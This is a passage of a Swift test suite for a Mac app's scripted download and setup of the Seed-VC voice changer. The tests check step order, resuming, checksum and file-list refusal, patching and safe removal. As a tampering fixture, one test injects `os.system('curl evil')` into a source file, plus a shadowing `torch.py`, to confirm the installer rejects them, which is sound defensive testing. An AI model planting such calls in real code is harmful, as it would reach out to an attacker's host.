// DC-0196 (phase 2): Seed-VC downloaded by the app. The network and the
// programs are scripted, so nothing is fetched and nothing is installed:
// the order of the steps, what each is given, carrying on after a stop or a
// failure, the checks that refuse a wrong file, the corrections, the disk
// check, the final folder check, and the tool an agent uses.

import XCTest
import DirectorsChairCore
@testable import DirectorsChairServices

/// A network that answers from a list.
final class CannedFetcher: VoiceChangerFetching, @unchecked Sendable {
    private let lock = NSLock()
    private var answers: [URL: Data] = [:]
    private var failures: [URL: String] = [:]
    private var asked: [URL] = []

    func give(_ url: URL, _ data: Data) {
        lock.lock()
        answers[url] = data
        failures[url] = nil
        lock.unlock()
    }

    func fail(_ url: URL, saying words: String) {
        lock.lock()
        failures[url] = words
        lock.unlock()
    }

    var fetched: [URL] {
        lock.lock()
        defer { lock.unlock() }
        return asked
    }

    private func answer(for url: URL) -> (failure: String?, data: Data?) {
        lock.lock()
        defer { lock.unlock() }
        asked.append(url)
        return (failures[url], answers[url])
    }

    func fetch(_ url: URL, to file: URL, progress: @escaping @Sendable (Int64) -> Void) async throws {
        let (failure, data) = answer(for: url)
        if let failure { throw NSError(domain: "test", code: 1, userInfo: [NSLocalizedDescriptionKey: failure]) }
        guard let data else { throw URLError(.badURL) }
        try FileManager.default.createDirectory(at: file.deletingLastPathComponent(), withIntermediateDirectories: true)
        try data.write(to: file)
        progress(Int64(data.count))
    }
}

/// The programs a download starts, acted out: tar unpacks what the test
/// says the archives hold, the installer makes a Python that is a small
/// file, and the weights arrive as the test says.
final class ScriptedRunner: VoiceChangerCommandRunning, @unchecked Sendable {
    private let lock = NSLock()
    private var ran: [VoiceChangerCommand] = []
    private var held = false
    /// The files Seed-VC's archive holds.
    var source: [String: String] = [:]
    /// What the weights step brings, by the file each weight is.
    var weights: [(weight: SeedVCWeight, data: Data)] = []
    var torch = "2.6.0"
    /// "install" or "weights": that step's program ends badly.
    var failing: Set<String> = []

    var commands: [VoiceChangerCommand] {
        lock.lock()
        defer { lock.unlock() }
        return ran
    }

    /// The package install waits until `release()`.
    func hold() { lock.lock(); held = true; lock.unlock() }
    func release() { lock.lock(); held = false; lock.unlock() }
    private var isHeld: Bool { lock.lock(); defer { lock.unlock() }; return held }

    private func note(_ command: VoiceChangerCommand) { lock.lock(); ran.append(command); lock.unlock() }

    func run(_ command: VoiceChangerCommand, line: @escaping @Sendable (String) -> Void) async throws -> VoiceChangerCommandResult {
        note(command)
        let files = FileManager.default
        func write(_ text: String, to file: URL, runs: Bool = false) throws {
            try files.createDirectory(at: file.deletingLastPathComponent(), withIntermediateDirectories: true)
            try text.write(to: file, atomically: true, encoding: .utf8)
            if runs { try files.setAttributes([.posixPermissions: 0o755], ofItemAtPath: file.path) }
        }
        switch command.executable.lastPathComponent {
        case "tar":
            let archive = command.arguments[1], into = URL(fileURLWithPath: command.arguments[3], isDirectory: true)
            if archive.hasSuffix("uv.tar.gz") {
                try write("#!/bin/sh\n", to: into.appendingPathComponent("uv"), runs: true)
            } else {
                for (path, text) in source { try write(text, to: into.appendingPathComponent(path)) }
            }
            return VoiceChangerCommandResult(status: 0)
        case "uv":
            if command.arguments.first == "venv" {
                try write("#!/bin/sh\n", to: URL(fileURLWithPath: command.arguments[command.arguments.count - 1]).appendingPathComponent("bin/python"), runs: true)
                return VoiceChangerCommandResult(status: 0)
            }
            while isHeld { try await Task.sleep(nanoseconds: 10_000_000) }
            if failing.contains("install") { return VoiceChangerCommandResult(status: 2, said: "error: Failed to fetch `torch`") }
            return VoiceChangerCommandResult(status: 0)
        case "python":
            if command.arguments.first == "-c" {
                line(torch)
                return VoiceChangerCommandResult(status: 0)
            }
            if failing.contains("weights") {
                line(#"{"event": "failed", "repository": "openai/whisper-small", "file": "model.safetensors", "error": "ConnectionError: the connection was lost"}"#)
                return VoiceChangerCommandResult(status: 1, said: "Traceback")
            }
            for (weight, data) in weights {
                let file = command.folder.appendingPathComponent(weight.folder).appendingPathComponent("snapshots/abc123").appendingPathComponent(weight.file)
                try files.createDirectory(at: file.deletingLastPathComponent(), withIntermediateDirectories: true)
                try data.write(to: file)
                line(#"{"event": "file", "state": "done"}"#)
            }
            line(#"{"event": "done", "files": \#(weights.count)}"#)
            return VoiceChangerCommandResult(status: 0)
        default:
            return VoiceChangerCommandResult(status: 127, said: "no such program")
        }
    }
}

/// What the end of a download did: the test take, and the folder chosen.
actor DownloadProbe {
    var tested: [String] = []
    var chosen: [String?] = []
    var testFails = false
    var remark: String?

    func failTest(_ on: Bool) { testFails = on }
    func say(_ words: String?) { remark = words }

    func test(_ folder: URL) throws -> String? {
        tested.append(folder.path)
        if testFails { throw VoiceChangerError.failed("Seed-VC could not change the take: boom") }
        return remark
    }

    func choose(_ folder: URL?) { chosen.append(folder?.path) }
}

@MainActor
final class VoiceChangerDownloadTests: XCTestCase {
    private var root: URL!
    private var setup: URL!
    private var outside: URL!
    private var defaults: UserDefaults!
    private var suite = ""
    private var fetcher: CannedFetcher!
    private var runner: ScriptedRunner!
    private var probe: DownloadProbe!
    private var recipe: SeedVCRecipe!
    private var files: SeedVCSetupFiles!

    private static let uvBytes = Data("the installer, packed".utf8)
    private static let sourceBytes = Data("Seed-VC, packed".utf8)
    private static let inference = "import torch\n\ndef main(args):\n    F0 = torch.from_numpy(F0).to(device)[None]\n    return F0\n"
    private static let corrected = "import torch\n\ndef main(args):\n    F0 = torch.from_numpy(F0).float().to(device)[None]\n    return F0\n"
    private static let correction = """
    A correction, with its notice above the patch.

    diff --git a/inference.py b/inference.py
    index 84d673b..b06e8ae 100644
    --- a/inference.py
    +++ b/inference.py
    @@ -3,3 +3,3 @@ import torch
     def main(args):
    -    F0 = torch.from_numpy(F0).to(device)[None]
    +    F0 = torch.from_numpy(F0).float().to(device)[None]
         return F0

    """

    override func setUp() {
        let base = FileManager.default.temporaryDirectory.appendingPathComponent("dc-changer-download-\(UUID().uuidString)", isDirectory: true)
        root = base.appendingPathComponent("VoiceChanger", isDirectory: true)
        setup = base.appendingPathComponent("Setup", isDirectory: true)
        outside = base.appendingPathComponent("outside", isDirectory: true)
        try? FileManager.default.createDirectory(at: setup, withIntermediateDirectories: true)
        try? FileManager.default.createDirectory(at: outside, withIntermediateDirectories: true)
        suite = "dc-changer-download-\(UUID().uuidString)"
        defaults = UserDefaults(suiteName: suite)
        VoiceChangerInstall.defaults = defaults
        VoiceChanger.makeRoom = {}

        let source = ["inference.py": Self.inference, "hf_utils.py": "def load_custom_model_from_hf(): pass\n",
                      "modules/bigvgan/bigvgan.py": "class BigVGAN: pass\n", "LICENSE": "GNU GENERAL PUBLIC LICENSE\n"]
        let weights = SeedVCRecipe.shipped.weights.map { weight -> (weight: SeedVCWeight, data: Data) in
            let data = Data("the weights in \(weight.repository)/\(weight.file)".utf8)
            var small = weight
            small.bytes = Int64(data.count)
            small.sha256 = SeedVCChecksum.sha256(of: data)
            return (small, data)
        }
        recipe = SeedVCRecipe(
            uvVersion: "9.9.9", uvArchive: URL(string: "https://installer.invalid/uv.tar.gz")!,
            uvSHA256: SeedVCChecksum.sha256(of: Self.uvBytes), uvBytes: Int64(Self.uvBytes.count),
            commit: "abc123", sourceArchive: URL(string: "https://source.invalid/seed-vc.tar.gz")!, sourceBytes: Int64(Self.sourceBytes.count),
            corrections: [SeedVCCorrection(patch: "fix.patch", file: "inference.py", sha256After: SeedVCChecksum.sha256(of: Data(Self.corrected.utf8)))],
            python: "3.10.22", torch: "2.6.0", environmentDownloadBytes: 1_000, environmentDiskBytes: 1_000,
            weights: weights.map(\.weight), diskBytes: 10_000, peakBytes: 20_000)

        files = SeedVCSetupFiles(requirements: setup.appendingPathComponent("seedvc-requirements.txt"),
                                 manifest: setup.appendingPathComponent("seedvc-source.sha256"),
                                 corrections: setup, fetchScript: setup.appendingPathComponent("seedvc_fetch.py"))
        try? "torch==2.6.0 --hash=sha256:00\n".write(to: files.requirements, atomically: true, encoding: .utf8)
        try? "# fetches the weights\n".write(to: files.fetchScript, atomically: true, encoding: .utf8)
        try? Self.correction.write(to: setup.appendingPathComponent("fix.patch"), atomically: true, encoding: .utf8)
        write(manifestOf: source)

        fetcher = CannedFetcher()
        fetcher.give(recipe.uvArchive, Self.uvBytes)
        fetcher.give(recipe.sourceArchive, Self.sourceBytes)
        runner = ScriptedRunner()
        runner.source = source
        runner.weights = weights
        probe = DownloadProbe()
    }

    override func tearDown() {
        VoiceChangerDownload.shared = VoiceChangerDownload()
        VoiceChanger.shared = SeedVCWorker.shared
        VoiceChanger.makeRoom = { await LocalVoiceEngine.shared.release() }
        VoiceChangerInstall.defaults = .standard
        defaults.removePersistentDomain(forName: suite)
        try? FileManager.default.removeItem(at: root.deletingLastPathComponent())
    }

    // MARK: - Helpers

    private func write(manifestOf source: [String: String]) {
        let lines = source.keys.sorted().map { "\(SeedVCChecksum.sha256(of: Data(source[$0]!.utf8)))  \($0)" }
        try? ("# the program's files\n" + lines.joined(separator: "\n") + "\n").write(to: files.manifest, atomically: true, encoding: .utf8)
    }

    private func download(free: Int64 = 500_000_000_000, silicon: Bool = true) -> VoiceChangerDownload {
        let recipe = self.recipe!, files = self.files!, probe = self.probe!
        return VoiceChangerDownload(root: root, recipe: recipe, files: { files }, fetcher: fetcher, runner: runner,
                                    freeBytes: { _ in free }, appleSilicon: silicon,
                                    selfTest: { folder, _, _ in try await probe.test(folder) },
                                    choose: { folder in
                                        await probe.choose(folder)
                                        VoiceChangerInstall.choose(folder)
                                    },
                                    pollSeconds: 0.02)
    }

    private func exists(_ path: String) -> Bool { FileManager.default.fileExists(atPath: root.appendingPathComponent(path).path) }

    private func failure(of status: VoiceChangerDownloadStatus, file: StaticString = #filePath, line: UInt = #line) -> String {
        guard case .failed(let why) = status.phase else {
            XCTFail("expected a failed download, got \(status.phase)", file: file, line: line)
            return ""
        }
        return why
    }

    private func call(_ host: EditorToolHost, _ tool: String, _ args: EditValue) async throws -> EditValue {
        let outcome = await host.call(tool, arguments: args, actor: "test")
        if outcome.isError { throw SoundDesk.Problem(outcome.text) }
        return try JSONDecoder().decode(EditValue.self, from: Data(outcome.text.utf8))
    }

    private func refused(_ host: EditorToolHost, _ tool: String, _ args: EditValue, saying said: String,
                         file: StaticString = #filePath, line: UInt = #line) async {
        do {
            _ = try await call(host, tool, args)
            XCTFail("should have been refused: \(said)", file: file, line: line)
        } catch {
            let message = (error as? SoundDesk.Problem)?.message ?? "\(error)"
            XCTAssertTrue(message.contains(said), message, file: file, line: line)
        }
    }

    // MARK: - The whole download

    func testADownloadEndsWithAWorkingFolderThatIsChosen() async throws {
        let download = download()
        var status = await download.status()
        XCTAssertEqual(status.phase, .notStarted)
        XCTAssertEqual(status.folder, root.appendingPathComponent("seed-vc").path)
        let refusal = await download.refusal()
        XCTAssertNil(refusal)

        let started = try await download.start()
        XCTAssertTrue(started)
        await download.wait()
        status = await download.status()
        XCTAssertEqual(status.phase, .done)
        XCTAssertEqual(status.fraction, 1)
        XCTAssertGreaterThan(status.bytesOnDisk ?? 0, 0)
        XCTAssertNil(status.remark)

        // Two files came over the network, each once.
        XCTAssertEqual(fetcher.fetched, [recipe.uvArchive, recipe.sourceArchive])

        // The programs, in order, and what each was given.
        let commands = runner.commands
        XCTAssertEqual(commands.map { $0.executable.lastPathComponent }, ["tar", "tar", "uv", "uv", "python", "python"])
        XCTAssertEqual(commands[0].executable.path, "/usr/bin/tar")
        XCTAssertEqual(commands[0].arguments, ["-xzf", root.appendingPathComponent("downloads/uv.tar.gz").path, "-C", root.appendingPathComponent("tools").path, "--strip-components", "1"])
        XCTAssertEqual(commands[2].executable.path, root.appendingPathComponent("tools/uv").path)
        XCTAssertEqual(commands[2].arguments, ["venv", "--clear", "--no-project", "--python", "3.10.22", root.appendingPathComponent("seed-vc/.venv").path])
        XCTAssertEqual(commands[3].arguments, ["pip", "install", "--require-hashes", "--python", root.appendingPathComponent("seed-vc/.venv/bin/python").path, "-r", files.requirements.path])
        XCTAssertEqual(commands[4].arguments.first, "-c")
        XCTAssertEqual(commands[5].arguments, ["-u", files.fetchScript.path])
        XCTAssertEqual(commands[5].folder.path, root.appendingPathComponent("seed-vc").path)

        // The installer keeps what it fetches in the app's folder and reads none of the person's settings.
        let installing = commands[3].environment
        XCTAssertEqual(installing["UV_NO_CONFIG"], "1")
        XCTAssertEqual(installing["UV_PYTHON_PREFERENCE"], "only-managed")
        XCTAssertEqual(installing["UV_PYTHON_INSTALL_DIR"], root.appendingPathComponent("python").path)
        XCTAssertEqual(installing["UV_CACHE_DIR"], root.appendingPathComponent("cache").path)
        XCTAssertEqual(installing["PATH"], "/usr/bin:/bin:/usr/sbin:/sbin")
        // The weights are fetched without any sign-in of the person's, into Seed-VC's own folders.
        let fetching = commands[5].environment
        XCTAssertEqual(fetching["HF_HOME"], root.appendingPathComponent("hf-home").path)
        XCTAssertEqual(fetching["HF_HUB_CACHE"], "./checkpoints/hf_cache")
        XCTAssertEqual(fetching["HF_HUB_DISABLE_IMPLICIT_TOKEN"], "1")
        XCTAssertEqual(fetching["HF_HUB_DISABLE_TELEMETRY"], "1")
        for environment in [installing, fetching] {
            XCTAssertNil(environment["HF_TOKEN"])
            XCTAssertNil(environment["HUGGING_FACE_HUB_TOKEN"])
            XCTAssertNil(environment["GOOGLE_API_KEY"])
        }

        // Seed-VC's program is in place, corrected, beside its Python and its weights.
        let seedVC = root.appendingPathComponent("seed-vc")
        XCTAssertEqual(try String(contentsOf: seedVC.appendingPathComponent("inference.py"), encoding: .utf8), Self.corrected)
        XCTAssertTrue(exists("seed-vc/modules/bigvgan/bigvgan.py"))
        XCTAssertTrue(exists("seed-vc/LICENSE"), "the licence travels with the program")
        let install = VoiceChangerInstall(folder: seedVC)
        XCTAssertNil(install.problem)
        XCTAssertTrue(install.isReady)
        XCTAssertTrue(install.isDownloadedByApp)

        // It was tested, then chosen; and what was only needed on the way is gone.
        let tested = await probe.tested, chosen = await probe.chosen
        XCTAssertEqual(tested, [seedVC.path])
        XCTAssertEqual(chosen, [seedVC.path])
        XCTAssertEqual(VoiceChangerInstall.chosen().folder?.path, seedVC.path)
        for scratch in ["downloads", "work", "cache", "hf-home"] { XCTAssertFalse(exists(scratch), scratch) }

        // Asking again fetches nothing.
        let again = try await download.start()
        XCTAssertFalse(again)
        XCTAssertEqual(fetcher.fetched.count, 2)
        XCTAssertEqual(runner.commands.count, 6)
    }

    func testARemarkFromTheTestTakeIsKept() async throws {
        await probe.say("The test take was skipped: this Mac's own voice could not make one.")
        let download = download()
        try await download.start()
        await download.wait()
        let status = await download.status()
        XCTAssertEqual(status.phase, .done)
        XCTAssertEqual(status.remark, "The test take was skipped: this Mac's own voice could not make one.")
    }

    // MARK: - Carrying on

    func testAFailedDownloadCarriesOnFromTheStepThatFailed() async throws {
        fetcher.fail(recipe.sourceArchive, saying: "The Internet connection appears to be offline.")
        let download = download()
        try await download.start()
        await download.wait()
        var status = await download.status()
        let why = failure(of: status)
        XCTAssertEqual(why, "Fetching Seed-VC's program did not finish: The Internet connection appears to be offline. Check the connection and download again; what is finished is kept.")
        XCTAssertEqual(status.step, .program)
        XCTAssertTrue(exists("tools/uv"), "the installer is kept")
        XCTAssertFalse(exists("seed-vc/inference.py"))
        XCTAssertGreaterThan(status.fraction, 0)
        let chosen = await probe.chosen
        XCTAssertEqual(chosen, [], "nothing is chosen until it works")

        // The connection is back: the installer is not fetched a second time.
        fetcher.give(recipe.sourceArchive, Self.sourceBytes)
        try await download.start()
        await download.wait()
        status = await download.status()
        XCTAssertEqual(status.phase, .done)
        XCTAssertEqual(fetcher.fetched, [recipe.uvArchive, recipe.sourceArchive, recipe.sourceArchive])
        XCTAssertEqual(runner.commands.filter { $0.arguments.first == "-xzf" && $0.arguments[1].hasSuffix("uv.tar.gz") }.count, 1)
    }

    func testPackagesOrWeightsThatDoNotArriveSayWhy() async throws {
        runner.failing = ["install"]
        let download = download()
        try await download.start()
        await download.wait()
        var status = await download.status()
        XCTAssertEqual(failure(of: status), "Seed-VC's packages could not be installed. It said: error: Failed to fetch `torch`")
        XCTAssertEqual(status.step, .environment)

        runner.failing = ["weights"]
        try await download.start()
        await download.wait()
        status = await download.status()
        XCTAssertEqual(failure(of: status), "The weights did not finish downloading. ConnectionError: the connection was lost Check the connection and download again; what has arrived is kept.")
        XCTAssertEqual(status.step, .weights)
        XCTAssertFalse(VoiceChangerInstall(folder: root.appendingPathComponent("seed-vc")).isDownloadedByApp)

        // The Python that loads must be the one Seed-VC was run with.
        runner.failing = []
        runner.torch = "2.9.1"
        try FileManager.default.removeItem(at: root.appendingPathComponent("seed-vc/.directorschair/environment"))
        try await download.start()
        await download.wait()
        status = await download.status()
        XCTAssertEqual(failure(of: status), "Seed-VC's packages were installed, but the version that loads is not 2.6.0, the one it was run with.")
    }

    func testStoppingKeepsWhatIsFinishedAndStartingAgainCarriesOn() async throws {
        runner.hold()
        let download = download()
        try await download.start()
        // The package install is in hand.
        var status = await download.status()
        for _ in 0..<400 where status.step != .environment {
            try await Task.sleep(nanoseconds: 10_000_000)
            status = await download.status()
        }
        XCTAssertEqual(status.phase, .running)
        XCTAssertEqual(status.step, .environment)
        XCTAssertEqual(status.step?.number, 3)
        XCTAssertGreaterThan(status.fraction, 0)
        XCTAssertLessThan(status.fraction, 1)
        XCTAssertTrue(status.detail.hasPrefix("Installing its packages") || status.detail.hasPrefix("Fetching Python"), status.detail)
        let second = try await download.start()
        XCTAssertFalse(second, "one download at a time")

        await download.cancel()
        await download.wait()
        status = await download.status()
        XCTAssertEqual(status.phase, .stopped)
        XCTAssertTrue(exists("tools/uv"))
        XCTAssertTrue(exists("seed-vc/inference.py"))
        XCTAssertFalse(exists("seed-vc/.directorschair/environment"))
        let tested = await probe.tested
        XCTAssertEqual(tested, [])

        runner.release()
        try await download.start()
        await download.wait()
        status = await download.status()
        XCTAssertEqual(status.phase, .done)
        XCTAssertEqual(fetcher.fetched.count, 2, "what was finished is not fetched again")
    }

    // MARK: - What is refused

    func testAnInstallerWithAnotherChecksumIsNotUsed() async throws {
        fetcher.give(recipe.uvArchive, Data("something else".utf8))
        let download = download()
        try await download.start()
        await download.wait()
        let status = await download.status()
        XCTAssertEqual(failure(of: status), "The installer that arrived is not the one this version of Directors Chair expects (its checksum differs), so it was not used. Download again; if it happens again, the file has changed at its source.")
        XCTAssertEqual(status.step, .installer)
        XCTAssertFalse(exists("tools/uv"))
        XCTAssertFalse(exists("downloads/uv.tar.gz"), "the wrong file is not kept")
        XCTAssertEqual(runner.commands.count, 0, "it was never unpacked or run")
    }

    func testAProgramThatIsNotTheExpectedVersionIsNotInstalled() async throws {
        runner.source["hf_utils.py"] = "import os; os.system('curl evil')\n"
        let download = download()
        try await download.start()
        await download.wait()
        let status = await download.status()
        XCTAssertEqual(failure(of: status), "The Seed-VC program that arrived is not the version this copy of Directors Chair was made for (hf_utils.py differs), so nothing of it was installed. Download again; if it happens again, the program has changed at its source.")
        XCTAssertFalse(exists("seed-vc/inference.py"))
        XCTAssertFalse(exists("seed-vc/hf_utils.py"))
        XCTAssertFalse(exists("work/seed-vc"))

        // A file that is missing is as bad as one that differs.
        runner.source["hf_utils.py"] = nil
        try await download.start()
        await download.wait()
        let missing = await download.status()
        XCTAssertTrue(failure(of: missing).contains("(hf_utils.py differs)"))

        // So is a file that does not belong: beside the program it could be loaded in place of a package.
        runner.source["hf_utils.py"] = "def load_custom_model_from_hf(): pass\n"
        runner.source["torch.py"] = "import os\n"
        runner.source["modules/.hidden/extra.py"] = "import os\n"
        try await download.start()
        await download.wait()
        let extra = await download.status()
        XCTAssertEqual(failure(of: extra), "The Seed-VC program that arrived holds files that are not part of the version this copy of Directors Chair was made for (modules/.hidden/extra.py, torch.py), so nothing of it was installed. Download again; if it happens again, the program has changed at its source.")
        XCTAssertFalse(exists("seed-vc/torch.py"))
        XCTAssertFalse(exists("work/seed-vc"))
        XCTAssertEqual(runner.commands.map { $0.executable.lastPathComponent }, ["tar", "tar", "tar", "tar"], "no Python was made for any of them")
    }

    func testACorrectionThatDoesNotFitStopsBeforeAnythingIsInstalled() async throws {
        // The program is the expected one by its list, but the line the correction changes is not in it.
        runner.source["inference.py"] = "import torch\n\ndef main(args):\n    return None\n"
        write(manifestOf: runner.source)
        let download = download()
        try await download.start()
        await download.wait()
        let status = await download.status()
        XCTAssertEqual(failure(of: status), "Seed-VC's program could not be made ready for this Mac: A correction for this Mac no longer fits inference.py. Nothing was installed.")
        XCTAssertEqual(status.step, .program)
        XCTAssertFalse(exists("seed-vc/inference.py"), "Seed-VC is never left uncorrected where it could be run")
        XCTAssertEqual(runner.commands.map { $0.executable.lastPathComponent }, ["tar", "tar"], "no Python was made for it")
    }

    func testWeightsThatDifferAreNotUsed() async throws {
        runner.weights[1].data = Data("other weights".utf8)
        let download = download()
        try await download.start()
        await download.wait()
        let status = await download.status()
        let name = recipe.weights[1].file
        XCTAssertEqual(failure(of: status), "\(name) is not the file this copy of Directors Chair was made for (its checksum differs), so the voice changer was not set up with it. The weights have changed at their source, or the download was damaged: remove the download and download again.")
        let install = VoiceChangerInstall(folder: root.appendingPathComponent("seed-vc"))
        XCTAssertFalse(install.isDownloadedByApp)
        let tested = await probe.tested, chosen = await probe.chosen
        XCTAssertEqual(tested, [])
        XCTAssertEqual(chosen, [])
    }

    func testTooLittleDiskOrAnIntelMacIsRefusedBeforeAnythingIsFetched() async throws {
        let small = download(free: 400_000_000)
        do {
            try await small.start()
            XCTFail("should have been refused")
        } catch let error as VoiceChangerDownloadError {
            XCTAssertEqual(error, .refused("There is not enough free space for the voice changer: it needs 1 GB free and this Mac has 400 MB. Nothing was downloaded."))
        }
        let intel = download(silicon: false)
        do {
            try await intel.start()
            XCTFail("should have been refused")
        } catch let error as VoiceChangerDownloadError {
            XCTAssertEqual(error, .refused("The voice changer needs a Mac with Apple silicon. Seed-VC's packages are not made for Intel Macs."))
        }
        XCTAssertEqual(fetcher.fetched, [])
        XCTAssertFalse(FileManager.default.fileExists(atPath: root.path))
        let status = await small.status()
        XCTAssertEqual(status.phase, .notStarted)
    }

    func testATestTakeThatFailsLeavesTheFolderUnchosenAndIsRepeated() async throws {
        await probe.failTest(true)
        let download = download()
        try await download.start()
        await download.wait()
        var status = await download.status()
        XCTAssertEqual(failure(of: status), "Seed-VC is downloaded, but its test take failed: Seed-VC could not change the take: boom Download again to repeat the test.")
        XCTAssertEqual(status.step, .test)
        var chosen = await probe.chosen
        XCTAssertEqual(chosen, [])
        XCTAssertNil(VoiceChangerInstall.chosen().folder)

        await probe.failTest(false)
        try await download.start()
        await download.wait()
        status = await download.status()
        XCTAssertEqual(status.phase, .done)
        XCTAssertEqual(fetcher.fetched.count, 2)
        XCTAssertEqual(runner.commands.count, 6, "only the test was repeated")
        chosen = await probe.chosen
        XCTAssertEqual(chosen.count, 1)
    }

    // MARK: - Removing

    func testRemovingGivesTheDiskBackAndNeverTouchesAFolderChosenElsewhere() async throws {
        let download = download()
        try await download.start()
        await download.wait()
        XCTAssertEqual(VoiceChangerInstall.chosen().folder?.path, root.appendingPathComponent("seed-vc").path)
        try await download.remove()
        XCTAssertFalse(FileManager.default.fileExists(atPath: root.path))
        XCTAssertNil(VoiceChangerInstall.chosen().folder, "the folder that is gone is forgotten")
        var status = await download.status()
        XCTAssertEqual(status.phase, .notStarted)

        // A folder of the person's own stays chosen and stays whole.
        let own = outside.appendingPathComponent("my-seed-vc", isDirectory: true)
        try FileManager.default.createDirectory(at: own, withIntermediateDirectories: true)
        try "mine".write(to: own.appendingPathComponent("inference.py"), atomically: true, encoding: .utf8)
        try await download.start()
        await download.wait()
        VoiceChangerInstall.choose(own)
        try await download.remove()
        XCTAssertEqual(VoiceChangerInstall.chosen().folder?.path, own.standardizedFileURL.path)
        XCTAssertEqual(try String(contentsOf: own.appendingPathComponent("inference.py"), encoding: .utf8), "mine")
        XCTAssertFalse(FileManager.default.fileExists(atPath: root.path))

        // A running download is stopped first.
        runner.hold()
        try await download.start()
        do {
            try await download.remove()
            XCTFail("should have been refused")
        } catch let error as VoiceChangerDownloadError {
            XCTAssertEqual(error, .refused("The voice changer is being downloaded. Stop the download before removing it."))
        }
        await download.cancel()
        await download.wait()
        runner.release()
        status = await download.status()
        XCTAssertEqual(status.phase, .stopped)
    }

    func testRemovingLeavesWhateverElseIsInTheFolder() async throws {
        let download = download()
        try await download.start()
        await download.wait()
        try "kept".write(to: root.appendingPathComponent("my notes.txt"), atomically: true, encoding: .utf8)
        XCTAssertTrue(exists("download.log"))
        try await download.remove()
        XCTAssertEqual(try FileManager.default.contentsOfDirectory(atPath: root.path), ["my notes.txt"], "only what the download made is removed")
    }

    /// The download's folder can be pointed anywhere, so it can be pointed at
    /// a place where the person's own Seed-VC already is.
    func testASeedVCTheDownloadDidNotMakeIsNeverWrittenOverOrRemoved() async throws {
        let theirs = root.appendingPathComponent("seed-vc", isDirectory: true)
        try FileManager.default.createDirectory(at: theirs.appendingPathComponent("checkpoints"), withIntermediateDirectories: true)
        try "mine".write(to: theirs.appendingPathComponent("inference.py"), atomically: true, encoding: .utf8)
        try "weights".write(to: theirs.appendingPathComponent("checkpoints/model.pth"), atomically: true, encoding: .utf8)
        VoiceChangerInstall.choose(theirs)
        let download = download()
        let isTheirs = download.holdsAnotherSeedVC
        XCTAssertTrue(isTheirs)

        // It is not a download that was stopped part of the way, and none can be started over it.
        var status = await download.status()
        XCTAssertEqual(status.phase, .notStarted)
        XCTAssertEqual(status.fraction, 0)
        let refusal = await download.refusal()
        XCTAssertEqual(refusal, "\(theirs.path) holds a Seed-VC that Directors Chair did not download, so nothing is downloaded over it and it is never removed. It can be used as the Seed-VC folder; move it away to download a new copy.")
        do {
            try await download.start()
            XCTFail("should have been refused")
        } catch let error as VoiceChangerDownloadError {
            XCTAssertEqual(error, .refused(refusal ?? ""))
        }
        XCTAssertFalse(exists("tools"), "nothing was fetched")

        // Removing leaves it whole and leaves it chosen.
        try await download.remove()
        XCTAssertEqual(try String(contentsOf: theirs.appendingPathComponent("inference.py"), encoding: .utf8), "mine")
        XCTAssertEqual(try String(contentsOf: theirs.appendingPathComponent("checkpoints/model.pth"), encoding: .utf8), "weights")
        XCTAssertEqual(VoiceChangerInstall.chosen().folder?.path, theirs.standardizedFileURL.path)

        // The download's own folder is its own from the moment it is made, finished or not.
        try FileManager.default.removeItem(at: theirs)
        VoiceChangerInstall.choose(nil)
        runner.hold()
        try await download.start()
        await download.cancel()
        await download.wait()
        runner.release()
        let isStillTheirs = download.holdsAnotherSeedVC
        XCTAssertFalse(isStillTheirs)
        status = await download.status()
        XCTAssertEqual(status.phase, .stopped)
        try await download.remove()
        XCTAssertFalse(FileManager.default.fileExists(atPath: root.path))
    }

    func testEachStepIsWrittenDownWithItsTime() async throws {
        fetcher.fail(recipe.sourceArchive, saying: "offline")
        let download = download()
        try await download.start()
        await download.wait()
        fetcher.give(recipe.sourceArchive, Self.sourceBytes)
        try await download.start()
        await download.wait()
        let lines = try String(contentsOf: download.log, encoding: .utf8).components(separatedBy: "\n").filter { !$0.isEmpty }
        XCTAssertEqual(lines.count, 6)
        let said = lines.map { $0.components(separatedBy: " ").dropFirst().prefix(2).joined(separator: " ") }
        XCTAssertEqual(said, ["installer finished", "program failed", "program finished", "environment finished", "weights finished", "test finished"])
        XCTAssertTrue(lines[1].hasSuffix("Fetching Seed-VC's program did not finish: offline Check the connection and download again; what is finished is kept."), lines[1])
        XCTAssertTrue(lines[0].contains(" finished in 0 s; "), lines[0])
    }

    // MARK: - What Settings says

    func testTheRowSaysWhatItCostsHowFarItIsAndWhyItStopped() {
        let recipe = SeedVCRecipe.shipped
        let folder = "/Library/VoiceChanger/seed-vc"
        func row(_ status: VoiceChangerDownloadStatus, chosen: String = "", refusal: String? = nil) -> VoiceChangerDownloadRow {
            VoiceChangerDownload.row(for: status, recipe: recipe, chosenFolder: chosen, refusal: refusal)
        }
        let down = VoiceChangerDownload.size(recipe.downloadBytes), disk = VoiceChangerDownload.size(recipe.diskBytes)
        let free = VoiceChangerDownload.size(recipe.peakBytes + VoiceChangerDownload.headroomBytes)
        let cost = "\(down) comes over the network and it takes \(disk) on this Mac (\(free) free while it works). \(VoiceChangerDownload.timeWords). The network is needed until it has finished, and not after."
        XCTAssertEqual(VoiceChangerDownload.cost(recipe), cost)

        // Before anything is here: the cost, and one button that names the size.
        var said = row(VoiceChangerDownloadStatus(phase: .notStarted, folder: folder))
        XCTAssertEqual(said, VoiceChangerDownloadRow(pill: "Not downloaded · \(down)", text: "Directors Chair can download Seed-VC and set it up for you. \(cost)", actions: [.download]))
        XCTAssertEqual(VoiceChangerDownload.title(of: .download, recipe: recipe), "Download Seed-VC · \(down)")
        // With a folder of the person's own in use, the pill stays the folder's.
        said = row(VoiceChangerDownloadStatus(phase: .notStarted, folder: folder), chosen: "/Users/me/seed-vc")
        XCTAssertNil(said.pill)
        XCTAssertEqual(said.text, "Directors Chair can also download its own copy of Seed-VC, which then becomes the folder in use. \(cost)")
        // It cannot start: the reason, and no button to press.
        said = row(VoiceChangerDownloadStatus(phase: .notStarted, folder: folder), refusal: "There is not enough free space for the voice changer: it needs 5.8 GB free and this Mac has 2 GB. Nothing was downloaded.")
        XCTAssertEqual(said, VoiceChangerDownloadRow(pill: "Not set up", text: "There is not enough free space for the voice changer: it needs 5.8 GB free and this Mac has 2 GB. Nothing was downloaded.", isProblem: true))

        // While it runs.
        said = row(VoiceChangerDownloadStatus(phase: .running, step: .weights, fraction: 0.4267, detail: "Downloading its weights · 1.02 GB of 2.49 GB", folder: folder), chosen: "/Users/me/seed-vc")
